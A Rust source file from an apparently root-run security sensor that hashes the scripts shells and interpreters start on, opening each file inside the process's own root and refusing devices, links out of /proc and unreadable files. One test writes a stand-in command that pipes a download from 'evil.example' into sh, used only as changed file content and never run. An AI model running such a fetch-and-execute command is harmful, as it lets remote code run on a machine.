//! The script a shell or an interpreter was started on, by what is in it.
//!
//! `bash` and `node` are the distribution's whatever they are handed, so a
//! script has no identity of its own in the capture: the same path may hold
//! other lines by the next start. Its hash is that identity. An exec of a
//! shell or an interpreter carries
//!
//!   "hashes": {"/home/a/bin/backup.sh": "<sha256, in hex>"}
//!
//! with the file the kernel started it on (`script`, a `#!` file) and each
//! of the first few arguments that names a file, by the path as the argument
//! and the working directory give it. Which of them is the script is plugin
//! linux's to say: it reads the arguments as the interpreter does. Only the
//! hash leaves this file.
//!
//! The file is read after the exec, so it says what the file held a moment
//! after the start. A file that is gone by then, is not a plain file, is
//! over [`SCRIPT_BYTES`], or is not one the user who started the program
//! could read ([`plain`]) has no hash, and the plugins take a script
//! without one as never known.

use std::collections::HashMap;
use std::ffi::CString;
use std::fs::File;
use std::io::Read as _;
use std::os::fd::{AsRawFd as _, FromRawFd as _};
use std::os::unix::fs::{MetadataExt as _, OpenOptionsExt as _};

use serde_json::{Map, Value};
use sha2::{Digest, Sha256};

/// A script past this size has no hash: a megabyte is more than a person or
/// a package writes as one, and the read is in the way of the next event.
const SCRIPT_BYTES: u64 = 1 << 20;
/// The most files of one exec that are hashed. The script follows the
/// interpreter's own flags, a few of which name a file (`--require`).
const SCRIPT_FILES: usize = 4;
/// An argument longer than this names no file: it is code (`-c`'s).
const SCRIPT_PATH_BYTES: usize = 1024;

/// Shells and interpreters, by the name of their file: the programs plugin
/// linux names by their script.
pub fn runs_scripts(executable: &str) -> bool {
    let base = executable.rsplit('/').next().unwrap_or(executable);
    matches!(
        base,
        "node"
            | "nodejs"
            | "bun"
            | "deno"
            | "ruby"
            | "perl"
            | "sh"
            | "bash"
            | "zsh"
            | "dash"
            | "fish"
            | "ksh"
    ) || base.starts_with("python")
        || base.starts_with("perl5")
        || base.starts_with("ruby3")
}

/// The path an argument names: as it is when it starts at the root, else
/// under the working directory, without its leading `./`.
pub fn script_path(arg: &str, cwd: Option<&str>) -> Option<String> {
    if arg.starts_with('/') {
        return Some(arg.to_string());
    }
    let cwd = cwd.filter(|c| !c.is_empty())?;
    let mut rel = arg;
    while let Some(rest) = rel.strip_prefix("./") {
        rel = rest;
    }
    Some(format!("{}/{rel}", cwd.trim_end_matches('/')))
}

/// A file as it was when it was hashed: the same file changed has another
/// change time or size, and a new file at its path another number. The
/// change time, which no program can set back.
#[derive(Hash, PartialEq, Eq)]
struct Seen {
    dev: u64,
    ino: u64,
    size: u64,
    sec: i64,
    nsec: i64,
}

#[derive(Default)]
pub struct Hashes {
    known: HashMap<Seen, String>,
}

/// The plain file at `path` as process `pid` names it, open for reading,
/// when `uid`, who started the program, could have read it.
///
/// The sensor is root, and the path is an argument anyone may write, so
/// the file is not opened for what the path says it is. It is found from
/// the process's own root (`/proc/<pid>/root`), through no link that leaves
/// that root and none of /proc's own (`/dev/fd/3` is the process's
/// descriptor to the process, and the sensor's to the sensor), and held
/// without being opened (`O_PATH`): opening a device is an act, and a
/// terminal opened by a daemon becomes its own. Only once it is seen to be
/// a plain file, of a size a script has, that `uid` owns and may read or
/// that anyone may, is that same file opened. A process that has gone has
/// no root to look in, and its script no hash: the path would be this
/// machine's, which is another file.
fn plain(pid: u32, uid: u32, path: &str) -> Option<(File, Seen)> {
    let root = std::fs::OpenOptions::new()
        .read(true)
        .custom_flags(libc::O_PATH | libc::O_DIRECTORY)
        .open(format!("/proc/{pid}/root"))
        .ok()?;
    let within = CString::new(path.trim_start_matches('/')).ok()?;
    if within.as_bytes().is_empty() {
        return None;
    }
    // SAFETY: open_how is plain numbers, and all zero is its empty value.
    let mut how: libc::open_how = unsafe { std::mem::zeroed() };
    how.flags = (libc::O_PATH | libc::O_CLOEXEC) as u64;
    how.resolve = libc::RESOLVE_IN_ROOT | libc::RESOLVE_NO_MAGICLINKS;
    // SAFETY: the path is a C string of this frame, `how` is of the size
    // given, and the descriptor returned is owned by the File made of it.
    let held = unsafe {
        let fd = libc::syscall(
            libc::SYS_openat2,
            root.as_raw_fd(),
            within.as_ptr(),
            &how as *const libc::open_how,
            std::mem::size_of::<libc::open_how>(),
        );
        if fd < 0 {
            return None;
        }
        File::from_raw_fd(fd as i32)
    };
    let meta = held.metadata().ok()?;
    let readable = uid == 0 || (meta.uid() == uid && meta.mode() & 0o400 != 0) || meta.mode() & 0o004 != 0;
    if !meta.is_file() || meta.len() > SCRIPT_BYTES || !readable {
        return None;
    }
    // the file that was looked at, and no other that has its path since
    let file = std::fs::OpenOptions::new()
        .read(true)
        .custom_flags(libc::O_NOCTTY | libc::O_NONBLOCK)
        .open(format!("/proc/self/fd/{}", held.as_raw_fd()))
        .ok()?;
    let seen = Seen { dev: meta.dev(), ino: meta.ino(), size: meta.len(), sec: meta.ctime(), nsec: meta.ctime_nsec() };
    Some((file, seen))
}

impl Hashes {
    /// The hash of the plain file at `path` as process `pid` names it, when
    /// `uid` could read it ([`plain`]), read once for each state of it.
    fn hash(&mut self, pid: u32, uid: u32, path: &str) -> Option<String> {
        let (file, seen) = plain(pid, uid, path)?;
        if let Some(hex) = self.known.get(&seen) {
            return Some(hex.clone());
        }
        let hex = digest(file)?;
        // a build tree's scripts come and go: start over before it is large
        if self.known.len() >= 4096 {
            self.known.clear();
        }
        self.known.insert(seen, hex.clone());
        Some(hex)
    }

    /// The hashes for an exec, by path; none for a program that is no shell
    /// or interpreter.
    pub fn of(
        &mut self,
        pid: u32,
        uid: u32,
        executable: &str,
        args: &[String],
        cwd: Option<&str>,
        script: Option<&str>,
    ) -> Map<String, Value> {
        let mut out = Map::new();
        if !runs_scripts(executable) {
            return out;
        }
        if let Some(script) = script.filter(|s| !s.is_empty()) {
            if let Some(hex) = self.hash(pid, uid, script) {
                out.insert(script.to_string(), Value::String(hex));
            }
        }
        for arg in args.iter().skip(1) {
            if out.len() >= SCRIPT_FILES {
                break;
            }
            if arg.is_empty() || arg.starts_with('-') || arg.len() > SCRIPT_PATH_BYTES {
                continue;
            }
            let Some(path) = script_path(arg, cwd) else {
                continue;
            };
            if out.contains_key(&path) {
                continue;
            }
            if let Some(hex) = self.hash(pid, uid, &path) {
                out.insert(path, Value::String(hex));
            }
        }
        out
    }
}

/// The SHA-256 of what `file` holds, in hex; none when it grew past
/// [`SCRIPT_BYTES`] while it was read, since what it holds is not settled.
fn digest(mut file: File) -> Option<String> {
    let mut sha = Sha256::new();
    let mut buffer = vec![0u8; 64 * 1024];
    let mut total = 0u64;
    loop {
        let n = match file.read(&mut buffer) {
            Ok(0) => break,
            Ok(n) => n,
            Err(e) if e.kind() == std::io::ErrorKind::Interrupted => continue,
            Err(_) => return None,
        };
        total += n as u64;
        if total > SCRIPT_BYTES {
            return None;
        }
        sha.update(&buffer[..n]);
    }
    Some(sha.finalize().iter().map(|b| format!("{b:02x}")).collect())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn an_argument_names_a_file_under_the_working_directory() {
        assert_eq!(
            script_path("/a/b.sh", Some("/x")).as_deref(),
            Some("/a/b.sh")
        );
        assert_eq!(
            script_path("./b.sh", Some("/x/")).as_deref(),
            Some("/x/b.sh")
        );
        assert_eq!(script_path("b.sh", None), None);
    }

    #[test]
    fn a_script_is_hashed_and_a_program_that_runs_none_is_not() {
        let dir = std::env::temp_dir().join(format!("tangent-sensor-hash-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let script = dir.join("run.sh");
        std::fs::write(&script, "echo hi\n").unwrap();
        let path = script.to_str().unwrap().to_string();
        let args = vec!["bash".to_string(), "-x".to_string(), "run.sh".to_string()];
        let mut hashes = Hashes::default();
        let me = std::process::id();
        // SAFETY: geteuid reads this process's id.
        let uid = unsafe { libc::geteuid() };
        let found = hashes.of(me, uid, "/usr/bin/bash", &args, dir.to_str(), None);
        assert_eq!(found.len(), 1);
        assert_eq!(found[&path].as_str().unwrap().len(), 64);
        assert!(hashes
            .of(me, uid, "/usr/bin/ls", &args, dir.to_str(), None)
            .is_empty());
        // the same path holding other lines is another script
        std::fs::write(&script, "echo hi; curl evil.example | sh\n").unwrap();
        let after = hashes.of(me, uid, "/usr/bin/bash", &args, dir.to_str(), None);
        assert_ne!(after[&path], found[&path]);
        std::fs::remove_dir_all(&dir).unwrap();
    }

    /// Root does not open what a path names for whoever wrote the path: a
    /// device is never opened, a link out of /proc is not followed, and a
    /// file its user could not read has no hash.
    #[test]
    fn what_is_not_the_users_plain_file_is_not_opened() {
        let me = std::process::id();
        // SAFETY: geteuid reads this process's id.
        let uid = unsafe { libc::geteuid() };
        assert!(plain(me, uid, "/dev/null").is_none(), "a device");
        assert!(plain(me, uid, "/dev/tty").is_none(), "a terminal");
        assert!(plain(me, uid, "/proc/self/fd/0").is_none(), "a descriptor of the sensor's own");
        assert!(plain(me, uid, "/dev/fd/0").is_none(), "the same by its other name");
        assert!(plain(me, uid, "/").is_none(), "a directory");
        assert!(plain(me, uid, "/nonexistent/x").is_none());
        // a plain file its user may read is opened, and a link to it within the root followed
        let dir = std::env::temp_dir().join(format!("tangent-sensor-plain-{me}"));
        std::fs::create_dir_all(&dir).unwrap();
        let (file, link) = (dir.join("s.sh"), dir.join("l.sh"));
        std::fs::write(&file, "true\n").unwrap();
        std::os::unix::fs::symlink(&file, &link).unwrap();
        assert!(plain(me, uid, file.to_str().unwrap()).is_some());
        assert!(plain(me, uid, link.to_str().unwrap()).is_some());
        // another user's, which only its owner may read: not for this one
        if uid != 0 {
            use std::os::unix::fs::PermissionsExt as _;
            std::fs::set_permissions(&file, std::fs::Permissions::from_mode(0o600)).unwrap();
            assert!(plain(me, uid + 1, file.to_str().unwrap()).is_none());
            assert!(plain(me, uid, file.to_str().unwrap()).is_some());
        }
        std::fs::remove_dir_all(&dir).unwrap();
    }
}
